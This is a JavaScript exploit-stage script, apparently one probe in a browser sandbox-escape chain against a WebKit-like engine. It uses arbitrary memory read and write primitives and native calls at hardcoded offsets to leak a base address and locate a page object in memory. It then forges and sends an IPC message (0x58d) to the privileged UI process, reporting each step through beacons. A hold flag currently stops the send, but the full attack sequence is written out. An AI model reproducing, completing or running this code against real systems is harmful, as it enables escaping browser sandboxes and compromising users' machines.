// probe516 — 0x58d RegisterEditCommandForUndo (class 0x8a, allowed async).
// First message that may legally carry header bit0 while the UIProcess waits.
// Body: u64 commandID (non-zero) + String label. Sends with options=1/wake.
const MSG = 0x58d;
const CMD = 0x1122334455667789n; // distinct from run 1492
let S = 0, enc = 0, label = 0, sImpl = 0, sData = 0, reserve = 0;
const HOLD = true; // 0x58d label/ownership audit in progress
let base = 0n, WP = 0n, conn = 0n, pageID = 0n, pagePtr = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
    const map = u64at(WP + 0x78n);
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const pvt = base + 0x31bc320n, svt = base + 0x31bc398n;
    for (let i = 0; i <= mask && i < 0x400 && pagePtr === 0n; i++) {
      try {
        const key = u64at(map + BigInt(i * 16));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = u64at(map + BigInt(i * 16 + 8));
        if (val < 0x1000n) continue;
        if (u64at(val) === pvt && u64at(val + 0x20n) === svt) { pageID = key; pagePtr = val; }
      } catch (e) {}
    }
  } catch (e) { beacon('P516ERR', String(e)); }
  S = malloc(8); write64(S, 0n);
  sData = malloc(8);
  write8(sData, 0x70); write8(sData + 1, 0x69); write8(sData + 2, 0x6e); write8(sData + 3, 0x67);
  sImpl = malloc(0x40);
  write32(sImpl + 4, 4); write64(sImpl + 8, BigInt(sData)); write32(sImpl + 0x10, 4);
  label = malloc(8); write64(label, BigInt(sImpl));
  globalThis.POC_ROUNDS = 1;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P516R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|pageID=0x${pageID.toString(16)}|page=0x${pagePtr.toString(16)}|S=0x${S.toString(16)}|sImpl=0x${sImpl.toString(16)}`);
  flush_beacons();
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (HOLD) return [ER];
  if (R === 0) return [{ address: Number(base) + 0x325e70, args: [0x240, 0, 0, 0, 0, 0], tag: 'alloc' }, ER];
  if (R === 1) {
    if (pagePtr < 0x1000n) { beacon('P516NO', 'page'); return [ER]; }
    return [{ address: Number(base) + 0x710dc0, args: [enc, MSG, Number(pageID), 0, 0, 0], tag: 'enc' }, ER];
  }
  if (R === 2) return [{ address: Number(base) + 0x711420, args: [enc, 8, 8, 0, 0, 0], tag: 'reserve' }, ER];
  if (R === 3) {
    if (!(reserve >= 0x1000)) { beacon('P516NO', `reserve=${reserve}`); return [ER]; }
    return [{ rax: CMD, address: t.store_rax, args: [reserve, 0, 0, 0, 0, 0], tag: 'cmd' }, ER];
  }
  if (R === 4) return [{ address: Number(base) + 0x708330, args: [enc, label, 0, 0, 0, 0], tag: 'label' }, ER];
  if (R === 5) return [{ address: Number(base) + 0x710ee0, args: [enc, 1, 0, 0, 0, 0], tag: 'flag0' }, ER];
  if (R === 6) return [{ address: Number(base) + 0x70b210, args: [Number(conn), S, 1, 0x100000002, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (HOLD) { beacon('P516HOLD', '0x58d audit in progress'); return true; }
  if (R === 0) { enc = n(v[1]); if (enc > 0) write64(S, BigInt(enc)); beacon('P516E', `enc=0x${enc.toString(16)}`); return false; }
  if (R === 1) { beacon('P516A', `enc=${n(v[1])}`); return false; }
  if (R === 2) { reserve = n(v[1]); beacon('P516P', `reserve=0x${(reserve >>> 0).toString(16)}`); return false; }
  if (R === 3) { beacon('P516W', `cmd=${n(v[1])}`); return false; }
  if (R === 4) { beacon('P516L', `label=${n(v[1])}`); return false; }
  if (R === 5) { beacon('P516F', `flag=${n(v[1])}`); return false; }
  if (R === 6) { const s = u64at(S); beacon('P516SEND', `send=${n(v[1])}|Sstar=0x${s.toString(16)}`); return true; }
  return false;
}
function poc_finish() {}
